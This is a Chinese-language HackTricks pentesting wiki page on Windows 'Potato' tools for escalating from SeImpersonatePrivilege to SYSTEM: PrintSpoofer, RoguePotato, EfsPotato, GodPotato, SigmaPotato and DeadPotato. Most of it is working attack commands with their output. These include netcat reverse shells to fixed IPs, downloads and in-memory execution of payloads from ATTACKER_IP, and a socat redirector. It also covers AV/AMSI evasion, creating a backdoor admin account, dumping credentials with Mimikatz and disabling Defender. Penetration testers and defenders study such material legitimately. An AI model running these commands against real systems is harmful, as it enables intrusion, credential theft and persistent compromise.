# <span class="translation-source-anchor" id="roguepotato-printspoofer-sharpefspotato-godpotato"></span>RoguePotato、PrintSpoofer、SharpEfsPotato、GodPotato

{{#include ../../banners/hacktricks-training.md}}

> [!WARNING]
> **JuicyPotato 在 Windows Server 2019 和 Windows 10 build 1809 及更高版本上无法运行**。不过，[**PrintSpoofer**](https://github.com/itm4n/PrintSpoofer)、[**RoguePotato**](https://github.com/antonioCoco/RoguePotato)、[**SharpEfsPotato**](https://github.com/bugch3ck/SharpEfsPotato)、[**GodPotato**](https://github.com/BeichenDream/GodPotato)、[**EfsPotato**](https://github.com/zcgonvh/EfsPotato)、[**DCOMPotato**](https://github.com/zcgonvh/DCOMPotato) 可用于**利用相同权限并获得 `NT AUTHORITY\SYSTEM`** 级别的访问权限。这篇[博客文章](https://itm4n.github.io/printspoofer-abusing-impersonate-privileges/)深入介绍了 `PrintSpoofer` 工具， 它可用于滥用 Windows 10 和 Server 2019 主机上的模拟权限；在这些主机上，JuicyPotato 已无法使用。<sup>[[1]](#references)[[2]](#references)[[3]](#references)[[4]](#references)[[5]](#references)[[6]](#references)[[7]](#references)</sup>

> [!TIP]
> SigmaPotato 是一个现代替代方案，在 2024–2025 年间持续维护（它是 GodPotato 的分支），新增了内存中使用/.NET 反射功能，并扩展了操作系统支持。请参阅下方的快速用法及参考资料中的代码库。

相关背景资料和手动技术页面：

{{#ref}}
seimpersonate-from-high-to-system.md
{{#endref}}

{{#ref}}
from-high-integrity-to-system-with-name-pipes.md
{{#endref}}

{{#ref}}
privilege-escalation-abusing-tokens.md
{{#endref}}

## <span class="translation-source-anchor" id="requirements-and-common-gotchas"></span>要求与常见问题

以下所有技术都依赖于滥用具备模拟功能的特权服务，且当前上下文必须持有以下任一权限：

- SeImpersonatePrivilege（最常见）或 SeAssignPrimaryTokenPrivilege
- 如果令牌已具有 SeImpersonatePrivilege，则无需高完整性级别（许多服务帐户通常如此，例如 IIS AppPool、MSSQL 等）。

快速检查权限：

```cmd
whoami /priv | findstr /i impersonate
```

操作说明：

- 如果你的 shell 在缺少 SeImpersonatePrivilege 的受限令牌下运行（某些情况下 Local Service/Network Service 常见），请使用 FullPowers 恢复该帐户的默认权限，然后运行 Potato。例如：`FullPowers.exe -c "cmd /c whoami /priv" -z`<sup>[[10]](#references)[[11]](#references)</sup>
- 同一服务帐户或登录会话下的一个进程令牌，可能比另一个令牌拥有更少的权限。在某些配置中，同一会话的命名管道客户端可能会暴露一个具有 SeImpersonatePrivilege 的不同令牌，但服务配置的 `RequiredPrivileges` 与 `whoami /priv` 描述的是不同内容，并不能证明此类令牌可用。在考虑模拟路径之前，请先验证实际令牌。
- PrintSpoofer 需要 Print Spooler 服务正在运行，并且可通过本地 RPC 端点 (spoolss) 访问。在 PrintNightmare 之后禁用了 Spooler 的强化环境中，建议改用 RoguePotato/GodPotato/DCOMPotato/EfsPotato。
- RoguePotato 需要可通过 TCP/135 访问的 OXID 解析器。如果出口流量受到阻止，请使用重定向器/端口转发工具（见下方示例）。请检查当前所用版本支持的标志。
- EfsPotato/SharpEfsPotato 会滥用 MS-EFSR；如果某个管道被阻止，请尝试其他管道（lsarpc、efsrpc、samr、lsass、netlogon）。
- RpcBindingSetAuthInfo 期间出现错误 0x6d3，通常表示 RPC 身份验证服务未知或不受支持；请尝试其他管道/传输方式，或确保目标服务正在运行。
- DeadPotato 等“全家桶”分支会捆绑额外的有效载荷模块（Mimikatz/SharpHound/关闭 Defender），这些模块会写入磁盘；与精简版原始工具相比，预计会更容易被 EDR 检测到。

## <span class="translation-source-anchor" id="quick-demo"></span>快速演示

### PrintSpoofer

```bash
c:\PrintSpoofer.exe -c "c:\tools\nc.exe 10.10.10.10 443 -e cmd"

--------------------------------------------------------------------------------

[+] Found privilege: SeImpersonatePrivilege

[+] Named pipe listening...

[+] CreateProcessAsUser() OK

NULL

```

Notes:
- 使用 -i 可在当前控制台中启动交互式进程，或使用 -c 运行单行命令。
- 需要 Spooler 服务。若该服务已禁用，此操作将失败。

### RoguePotato

```bash
c:\RoguePotato.exe -r 10.10.10.10 -e "cmd.exe /c whoami" -l 9999
```

在[上游用法](https://github.com/antonioCoco/RoguePotato#usage)中，`-e`用于提供命令，`-l`用于选择本地解析器端口，可选的`-c`用于选择 CLSID。如果 COM 激活启动的服务，其可执行文件路径已被修改，那么该服务可以独立于令牌模拟执行被更改的命令；在将观察到的 SYSTEM 执行归因于此技术之前，请先检查服务配置。

如果出站端口 135 被阻止，可通过重定向器上的 socat 转发 OXID 解析器：<sup>[[9]](#references)</sup>

```bash
# On attacker redirector (must listen on TCP/135 and forward to victim:9999)
socat tcp-listen:135,reuseaddr,fork tcp:VICTIM_IP:9999

# On victim, run RoguePotato with local resolver on 9999 and -r pointing to the redirector IP
RoguePotato.exe -r REDIRECTOR_IP -e "cmd.exe /c whoami" -l 9999
```

### PrintNotifyPotato

PrintNotifyPotato 是一种于 2022 年底发布的新型 COM 滥用技术，目标是**PrintNotify**服务，而非 Spooler/BITS。该二进制文件会实例化 PrintNotify COM 服务器，替换为伪造的`IUnknown`，然后通过`CreatePointerMoniker`触发特权回调。当 PrintNotify 服务（以**SYSTEM**身份运行）回连时，进程会复制返回的令牌，并以完整权限启动指定的载荷。<sup>[[13]](#references)</sup>

关键操作说明：

* 适用于 Windows 10/11 和 Windows Server 2012–2022，前提是已安装 Print Workflow/PrintNotify 服务（即使在 PrintNightmare 之后禁用了旧版 Spooler，该服务仍然存在）。
* 调用上下文必须持有**SeImpersonatePrivilege**（IIS APPPOOL、MSSQL 和计划任务服务帐户通常都具备此权限）。
* 支持直接执行命令或交互模式，因此你可以留在原始控制台中。示例：

  ```cmd
  PrintNotifyPotato.exe cmd /c "powershell -ep bypass -File C:\ProgramData\stage.ps1"
  PrintNotifyPotato.exe whoami
  ```

* 由于它完全基于 COM，因此不需要命名管道侦听器或外部重定向器；在 Defender 会阻止 RoguePotato 的 RPC 绑定的主机上，它可以直接替代 RoguePotato。

Ink Dragon 等攻击者在 SharePoint 上通过 ViewState RCE 获得访问权限后，会立即运行 PrintNotifyPotato，将权限从`w3wp.exe`工作进程提升至 SYSTEM，然后安装 ShadowPad。<sup>[[14]](#references)</sup>

### SharpEfsPotato

```bash
> SharpEfsPotato.exe -p C:\Windows\system32\WindowsPowerShell\v1.0\powershell.exe -a "whoami | Set-Content C:\temp\w.log"
SharpEfsPotato by @bugch3ck
  Local privilege escalation from SeImpersonatePrivilege using EfsRpc.

  Built from SweetPotato by @_EthicalChaos_ and SharpSystemTriggers/SharpEfsTrigger by @cube0x0.

[+] Triggering name pipe access on evil PIPE \\localhost/pipe/c56e1f1f-f91c-4435-85df-6e158f68acd2/\c56e1f1f-f91c-4435-85df-6e158f68acd2\c56e1f1f-f91c-4435-85df-6e158f68acd2
df1941c5-fe89-4e79-bf10-463657acf44d@ncalrpc:
[x]RpcBindingSetAuthInfo failed with status 0x6d3
[+] Server connected to our evil RPC pipe
[+] Duplicated impersonation token ready for process creation
[+] Intercepted and authenticated successfully, launching program
[+] Process created, enjoy!

C:\temp>type C:\temp\w.log
nt authority\system
```

### EfsPotato

```bash
> EfsPotato.exe "whoami"
Exploit for EfsPotato(MS-EFSR EfsRpcEncryptFileSrv with SeImpersonatePrivilege local privalege escalation vulnerability).
Part of GMH's fuck Tools, Code By zcgonvh.
CVE-2021-36942 patch bypass (EfsRpcEncryptFileSrv method) + alternative pipes support by Pablo Martinez (@xassiz) [www.blackarrow.net]

[+] Current user: NT Service\MSSQLSERVER
[+] Pipe: \pipe\lsarpc
[!] binding ok (handle=aeee30)
[+] Get Token: 888
[!] process with pid: 3696 created.
==============================
[x] EfsRpcEncryptFileSrv failed: 1818

nt authority\system
```

提示：如果某个管道失败或被 EDR 阻止，请尝试其他受支持的管道：

```text
EfsPotato <cmd> [pipe]
  pipe -> lsarpc|efsrpc|samr|lsass|netlogon (default=lsarpc)
```

### GodPotato

```bash
> GodPotato -cmd "cmd /c whoami"
# You can achieve a reverse shell like this.
> GodPotato -cmd "nc -t -e C:\Windows\System32\cmd.exe 192.168.1.102 2012"
```

Notes:
- 只要具备 SeImpersonatePrivilege，即可在 Windows 8/8.1–11 和 Server 2012–2022 上运行。
- 获取与已安装运行时相匹配的二进制文件（例如，在现代版 Server 2022 上使用`GodPotato-NET4.exe`）。
- 如果你的初始执行方式是超时时间较短的 WebShell/UI，请将载荷暂存为脚本，再让 GodPotato 运行该脚本，而不要使用冗长的内联命令。<sup>[[12]](#references)</sup>

在可写 IIS 网站根目录中快速暂存的示例：

```powershell
iwr http://ATTACKER_IP/GodPotato-NET4.exe -OutFile gp.exe
iwr http://ATTACKER_IP/shell.ps1 -OutFile shell.ps1  # contains your revshell
./gp.exe -cmd "powershell -ep bypass C:\inetpub\wwwroot\shell.ps1"
```

### DCOMPotato

![图像](https://github.com/user-attachments/assets/a3153095-e298-4a4b-ab23-b55513b60caa)

DCOMPotato 提供了两个变体，针对默认使用 RPC_C_IMP_LEVEL_IMPERSONATE 的服务 DCOM 对象。构建或使用提供的二进制文件，然后运行命令：

```cmd
# PrinterNotify variant
PrinterNotifyPotato.exe "cmd /c whoami"

# McpManagementService variant (Server 2022 also)
McpManagementPotato.exe "cmd /c whoami"
```

### <span class="translation-source-anchor" id="sigmapotato-updated-godpotato-fork"></span>SigmaPotato（更新版 GodPotato 分支）

SigmaPotato 增添了许多现代化功能，例如通过 .NET 反射在内存中执行，以及 PowerShell 反向 Shell 辅助功能。<sup>[[8]](#references)</sup>

```powershell
# Load and execute from memory (no disk touch)
[System.Reflection.Assembly]::Load((New-Object System.Net.WebClient).DownloadData("http://ATTACKER_IP/SigmaPotato.exe"))
[SigmaPotato]::Main("cmd /c whoami")

# Or ask it to spawn a PS reverse shell
[SigmaPotato]::Main(@("--revshell","ATTACKER_IP","4444"))
```

2024–2025 年版本（v1.2.x）的其他优势：
- 内置反向 Shell 标志 `--revshell`，并取消了 PowerShell 的 1024 字符限制，因此可以一次性执行较长的 AMSI 绕过载荷。
- 支持反射的语法（`[SigmaPotato]::Main()`），此外还可通过 `VirtualAllocExNuma()` 使用一种初级 AV 规避技巧，以干扰简单的启发式检测。
- 另有针对 .NET 2.0 编译的 `SigmaPotatoCore.exe`，适用于 PowerShell Core 环境。

### <span class="translation-source-anchor" id="deadpotato-2024-godpotato-rework-with-modules"></span>DeadPotato（2024 年加入模块的 GodPotato 重制版）

DeadPotato 保留了 GodPotato 的 OXID/DCOM 模拟链，并内置了后渗透辅助功能，操作人员可立即获取 SYSTEM 权限并执行持久化/收集操作，无需额外工具。<sup>[[15]](#references)</sup>

常用模块（均需要 SeImpersonatePrivilege）：

- `-cmd "<cmd>"` — 以 SYSTEM 身份启动任意命令。
- `-rev <ip:port>` — 快速建立反向 Shell。
- `-newadmin user:pass` — 创建本地管理员账户以实现持久化。
- `-mimi sam|lsa|all` — 放置并运行 Mimikatz 以转储凭据（会写入磁盘，动静较大）。
- `-sharphound` — 以 SYSTEM 身份运行 SharpHound 收集数据。
- `-defender off` — 关闭 Defender 实时保护（动静很大）。

单行命令示例：

```cmd
# Blind reverse shell
DeadPotato.exe -rev 10.10.14.7:4444

# Drop an admin for later login
DeadPotato.exe -newadmin pwned:P@ssw0rd!

# Run SharpHound immediately after priv-esc
DeadPotato.exe -sharphound
```

由于附带了额外的二进制文件，预计会触发更多 AV/EDR 告警；需要隐蔽时，请使用更精简的 GodPotato/SigmaPotato。

## <span class="translation-source-anchor" id="references"></span>参考资料

- [1] [PrintSpoofer – 滥用 Windows 10 和 Server 2019 上的模拟权限](https://itm4n.github.io/printspoofer-abusing-impersonate-privileges/)
- [2] [itm4n/PrintSpoofer](https://github.com/itm4n/PrintSpoofer)
- [3] [antonioCoco/RoguePotato](https://github.com/antonioCoco/RoguePotato)
- [4] [bugch3ck/SharpEfsPotato](https://github.com/bugch3ck/SharpEfsPotato)
- [5] [BeichenDream/GodPotato](https://github.com/BeichenDream/GodPotato)
- [6] [zcgonvh/EfsPotato](https://github.com/zcgonvh/EfsPotato)
- [7] [zcgonvh/DCOMPotato](https://github.com/zcgonvh/DCOMPotato)
- [8] [tylerdotrar/SigmaPotato](https://github.com/tylerdotrar/SigmaPotato)
- [9] [没有 JuicyPotato 了？老故事，欢迎 RoguePotato](https://decoder.cloud/2020/05/11/no-more-juicypotato-old-story-welcome-roguepotato/)
- [10] [FullPowers – 为服务帐户恢复默认令牌权限](https://github.com/itm4n/FullPowers)
- [11] [HTB：Media — WMP NTLM 泄露 → NTFS 连接点指向 webroot 实现 RCE → 使用 FullPowers + GodPotato 提权至 SYSTEM](https://0xdf.gitlab.io/2025/09/04/htb-media.html)
- [12] [HTB：Job — LibreOffice 宏 → IIS WebShell → 使用 GodPotato 提权至 SYSTEM](https://0xdf.gitlab.io/2026/01/26/htb-job.html)
- [13] [BeichenDream/PrintNotifyPotato](https://github.com/BeichenDream/PrintNotifyPotato)
- [14] [Check Point Research – 深入 Ink Dragon：揭示隐蔽攻击行动的中继网络及其内部运作](https://research.checkpoint.com/2025/ink-dragons-relay-network-and-offensive-operation/)
- [15] [DeadPotato – 重制版 GodPotato，内置后渗透模块](https://github.com/lypd0/DeadPotato)

{{#include ../../banners/hacktricks-training.md}}
